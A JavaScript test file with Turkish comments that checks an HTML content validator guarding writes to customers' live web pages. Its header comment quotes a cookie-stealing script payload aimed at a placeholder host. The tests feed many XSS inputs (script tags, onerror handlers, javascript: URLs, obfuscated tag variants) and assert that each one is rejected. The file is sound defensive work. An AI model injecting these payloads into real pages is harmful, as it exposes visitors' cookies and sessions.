/**
 * DEĞİŞİKLİK İÇERİĞİ DENETİMİ nöbetçileri.
 *
 * ⚠️⚠️⚠️ BU DOSYA BİR GÜVENLİK KAPISINI KORUYOR ve bir denetim bulgusundan
 *    doğdu (2026-09-06, uçtan uca ölçüldü). `tur` çağırandan geliyordu ve
 *    yalnız KADEME ETİKETİNİ seçiyordu; içeriğin o türle ilgisi olup
 *    olmadığına hiçbir katman bakmıyordu:
 *
 *      tur: 'ALT_METIN'  (kademe 0: onay yok, toplu uygulanabilir)
 *      sonrasi: '<img ...><script>fetch("https://.../"+document.cookie)</script>'
 *
 *    satır deftere giriyor, onaylanıyor, uygulanıyor, edge ucundan eklentiye
 *    servis ediliyor ve ziyaretçiye giden gövdeye basılıyordu.
 *
 * ⚠️⚠️ BU İDDİALAR GEVŞETİLEMEZ. Bir tür için etiket eklemek, o etiketin
 *    müşterinin canlı sayfasına yazılabilmesi demek.
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  degisiklikIcerigiDenetle, parcaDenetle, adresGuvenli, yasakOznitelikMi, IZINLI_ETIKETLER,
} from '../services/coding/degisiklikDenetimi.js';
import { TURLER } from '../services/coding/risk.js';

const KOK = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

const red = (tur, sonrasi, oncesi = null) =>
  assert.throws(() => degisiklikIcerigiDenetle({ tur, oncesi, sonrasi }));
const gec = (tur, sonrasi, oncesi = null) =>
  assert.doesNotThrow(() => degisiklikIcerigiDenetle({ tur, oncesi, sonrasi }));

/* ───────────────── enjeksiyon yolları ───────────────── */

test('⚠️⚠️ BETİK ETİKETİ KADEME 0 TÜRLERİNE GİREMİYOR', () => {
  red('ALT_METIN', '<img src="/f.jpg" alt="x"><script>fetch("//kotu")</script>');
  red('IC_BAGLANTI', '<a href="/x">m</a><script src="//kotu"></script>');
  red('PRECONNECT', '<link rel="preconnect" href="https://a.com"><script>1</script>');
});

test('⚠️⚠️ OLAY ÖZNİTELİĞİ REDDEDİLİYOR (betik etiketi olmadan betik)', () => {
  /* `<img onerror=...>` etiket beyaz listesini tamamen atlar. */
  for (const oz of ['onerror', 'onload', 'onclick', 'onmouseover', 'ONERROR']) {
    red('ALT_METIN', `<img src="/f.jpg" ${oz}="alert(1)">`);
  }
  assert.ok(yasakOznitelikMi('onfocus'));
  assert.ok(!yasakOznitelikMi('alt'));
});

test('⚠️⚠️ `javascript:` VE `data:text/html` ADRESLERİ REDDEDİLİYOR', () => {
  red('IC_BAGLANTI', '<a href="javascript:alert(1)">m</a>');
  red('IC_BAGLANTI', '<a href="data:text/html,<script>1</script>">m</a>');
  /* SVG de dışarıda: SVG içinde betik çalışır. */
  assert.equal(adresGuvenli('data:image/svg+xml;base64,AAA'), false);
  assert.equal(adresGuvenli('data:image/png;base64,AAA'), true);
  assert.equal(adresGuvenli('javascript:alert(1)'), false);
  assert.equal(adresGuvenli('/goreli/yol'), true);
  assert.equal(adresGuvenli('https://a.com/x'), true);
});

test('⚠️⚠️ `style` VE `class` YASAK (sayfa gizleme ve tema bozma)', () => {
  /* Ayrı bir denetim bulgusu: kademe 0 bir öznitelik yazımı `display:none` ile
     sayfayı görünmez kılabiliyor ve iki sağlık kapısı da bunu görmüyordu. */
  red('ALT_METIN', '<img src="/f.jpg" style="display:none">');
  red('ALT_METIN', '<img src="/f.jpg" class="gizli">');
});

test('⚠️⚠️ SCRIPT_DEFER `<script>`E İZİN VERİYOR AMA GÖVDESİNE VERMİYOR', () => {
  /* İşi bir betiğe `defer` yazmak; İÇİNE kod koymak apayrı bir fiil. */
  gec('SCRIPT_DEFER', '<script defer src="/a.js"></script>', '<script src="/a.js"></script>');
  red('SCRIPT_DEFER', '<script defer>evil()</script>');
});

test('⚠️⚠️ TÜRÜN İZİN VERMEDİĞİ ETİKET REDDEDİLİYOR', () => {
  red('IC_BAGLANTI', '<iframe src="//kotu"></iframe>');
  red('ALT_METIN', '<a href="/x">m</a>');
  red('PRECONNECT', '<img src="/f.jpg">');
  red('IC_BAGLANTI', '<object data="//kotu"></object>');
  red('IC_BAGLANTI', '<form action="//kotu"><input></form>');
});

test('⚠️⚠️ `oncesi` DE DENETLENİYOR (geri alma onu sayfaya GERİ YAZIYOR)', () => {
  assert.throws(() => degisiklikIcerigiDenetle({
    tur: 'ALT_METIN',
    oncesi: '<img src="/f.jpg" onerror="alert(1)">',
    sonrasi: '<img src="/f.jpg" alt="x">',
  }));
});

/* ───────────────── meşru olanlar geçiyor ───────────────── */

test('⚠️ meşru düzeltmeler engellenmiyor', () => {
  gec('ALT_METIN', '<img src="/f.jpg" alt="Çatı yalıtımı">', '<img src="/f.jpg">');
  gec('IC_BAGLANTI', '<a href="/mantolama">mantolama</a>', 'mantolama');
  gec('GORSEL_LAZY', '<img src="/f.jpg" loading="lazy">', '<img src="/f.jpg">');
  gec('PRECONNECT', '<link rel="preconnect" href="https://fonts.gstatic.com">');
  gec('ANLAMLI_ETIKET', '<nav>', '<div>');
  gec('BASLIK_HIYERARSISI', '<h2>', '<h1>');
  /* Metin (etiketsiz) her türde serbest: sarmalama öncesi hâli budur. */
  gec('IC_BAGLANTI', 'düz metin');
  gec('ALT_METIN', '');
  gec('ALT_METIN', null);
});

/* ───────────────── sözleşme bütünlüğü ───────────────── */

test('⚠️⚠️ HER RİSK TÜRÜNÜN BİR İZİN LİSTESİ VAR', () => {
  /* Listesi olmayan bir tür, denetimden GEÇEMEZ hâle gelir (fail-closed) ama
     bunu ancak o tür ilk kez üretildiğinde görürüz. */
  const turler = Object.keys(TURLER);
  assert.ok(turler.length >= 12, `tür listesi kısa (${turler.length}); nöbetçi boşa dönüyor`);
  for (const t of turler) {
    assert.ok(Object.hasOwn(IZINLI_ETIKETLER, t), `${t}: izinli etiket listesi yok`);
    assert.ok(IZINLI_ETIKETLER[t].length >= 1, `${t}: izin listesi boş`);
  }
});

test('⚠️⚠️ TEHLİKELİ ETİKETLER HİÇBİR TÜRDE İZİNLİ DEĞİL', () => {
  const tehlikeli = ['iframe', 'object', 'embed', 'form', 'base', 'meta', 'style', 'svg'];
  for (const [tur, liste] of Object.entries(IZINLI_ETIKETLER)) {
    for (const t of tehlikeli) {
      assert.ok(!liste.includes(t), `${tur}: "${t}" izinli listede`);
    }
  }
  /* `script` YALNIZ `SCRIPT_DEFER`da ve gerekçesi dosyada yazılı. */
  const scriptli = Object.entries(IZINLI_ETIKETLER).filter(([, l]) => l.includes('script')).map(([t]) => t);
  assert.deepEqual(scriptli, ['SCRIPT_DEFER']);
});

test('⚠️⚠️ BİLİNMEYEN TÜR SESSİZ GEÇMİYOR', () => {
  assert.throws(() => degisiklikIcerigiDenetle({ tur: 'UYDURMA', sonrasi: '<b>x</b>' }));
  /* Prototip adı da tür sanılmıyor. */
  assert.throws(() => degisiklikIcerigiDenetle({ tur: 'constructor', sonrasi: '<b>x</b>' }));
  assert.equal(parcaDenetle('<b>x</b>', 'toString').gecti, false);
});

test('⚠️⚠️ DENETİM AYRIŞTIRICIYLA YAPILIYOR, DÜZENLİ İFADEYLE DEĞİL', () => {
  /* Düzenli ifade `<scr\nipt`, `<SCRIPT/`, `<img/onerror=` gibi biçimleri
     atlatır; tarayıcının gördüğü ağacı görmek şart. */
  red('ALT_METIN', '<img src="/f.jpg"/onerror="alert(1)">');
  red('ALT_METIN', '<IMG SRC="/f.jpg" OnErRoR="alert(1)">');
  red('IC_BAGLANTI', '<a href="/x">m</a><SCRIPT >1</SCRIPT>');

  const kod = readFileSync(path.join(KOK, 'services/coding/degisiklikDenetimi.js'), 'utf8');
  assert.match(kod, /from 'cheerio'/, 'ayrıştırıcı kullanılmıyor');
});

test('⚠️⚠️ DENETİM TEK YAZMA KAPISINDA (uçta değil)', () => {
  /* Uçta yapmak, yarın eklenen ikinci bir üreticinin kapıyı atlaması demekti. */
  const yaz = readFileSync(path.join(KOK, 'services/coding/degisiklik.js'), 'utf8');
  const bas = yaz.indexOf('export async function degisiklikYaz');
  assert.ok(bas > -1, 'yazma fonksiyonu bulunamadı');
  /* ⚠️ Gövde bir SONRAKİ `export`a kadar alınıyor. İki basit yol da yanlış
     çıktı ve ikisi de kendi nöbetçim tarafından yakalandı: ilk `\n}` iç
     bloklardan birini yakalıyordu, süslü parantez sayacı ise fonksiyonun
     YIKIM PARAMETRESİNİ (`{ tenantId, ... } = {}`) gövde sanıyordu. */
  const sonrakiExport = yaz.indexOf('\nexport ', bas + 10);
  const govde = yaz.slice(bas, sonrakiExport === -1 ? undefined : sonrakiExport);
  assert.ok(govde.length > 500, `gövde çok kısa (${govde.length}); ayıklama bozuk`);
  assert.match(govde, /degisiklikIcerigiDenetle\(\{ tur, oncesi, sonrasi \}\)/,
    'yazma yolu içerik denetimini çağırmıyor');
});
